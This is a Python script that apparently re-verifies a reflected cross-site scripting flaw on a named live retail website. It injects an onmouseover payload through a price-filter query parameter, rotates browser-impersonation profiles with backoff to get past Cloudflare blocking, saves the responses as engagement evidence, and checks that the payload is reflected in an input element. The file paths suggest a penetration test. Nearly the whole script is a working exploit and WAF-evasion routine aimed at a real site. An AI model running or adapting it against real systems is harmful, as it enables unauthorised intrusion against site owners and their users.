#!/usr/bin/env python3
"""Patient re-verification of the wondertech price-filter XSS with backoff."""
import re
import time

from curl_cffi import requests

BASE = "https://wondertech.ua/cables"
PAYLOAD = '11/2011%22onmouseover%3Ddocument.body.dataset.pwned%3D1%20x%3D%22'
OUT = "/root/engagements/wondertech.ua/evidence"
PROFILES = ("safari17_0", "safari15_5", "chrome110")


def fetch(url, attempts=3):
    for attempt in range(attempts):
        profile = PROFILES[attempt % len(PROFILES)]
        try:
            s = requests.Session(impersonate=profile, trust_env=False)
            r = s.get(url, timeout=60)
            if r.status_code == 200 and len(r.content) > 100000:
                return r, profile
            print("  attempt %d %s -> http %s bytes %d" % (attempt + 1, profile,
                                                           r.status_code, len(r.content)))
        except Exception as exc:
            print("  attempt %d %s -> %s" % (attempt + 1, profile, str(exc)[:110]))
        time.sleep(45)
    return None, None


print("== baseline")
base, prof = fetch(BASE)
if base is None:
    raise SystemExit("baseline blocked by Cloudflare")
open(OUT + "/mission-baseline.html", "wb").write(base.content)
print("baseline ok profile=%s bytes=%d cf=%s" % (prof, len(base.content), base.headers.get("cf-ray")))

time.sleep(20)
print("== exploit")
exp_url = BASE + "?extra_fields_sl[export_43][min]=" + PAYLOAD
exp, prof2 = fetch(exp_url)
if exp is None:
    raise SystemExit("exploit request blocked by Cloudflare")
open(OUT + "/mission-exploit.html", "wb").write(exp.content)
print("exploit ok profile=%s bytes=%d cf=%s" % (prof2, len(exp.content), exp.headers.get("cf-ray")))

needle = "onmouseover=document.body.dataset.pwned"
print("payload_in_baseline=%d payload_in_exploit=%d" % (base.text.count(needle), exp.text.count(needle)))
sink = re.search(r'<input[^>]*id="ch_slider_from_export_43"[^>]*>', exp.text)
print("sink:", (sink.group(0)[:400] if sink else "not found"))
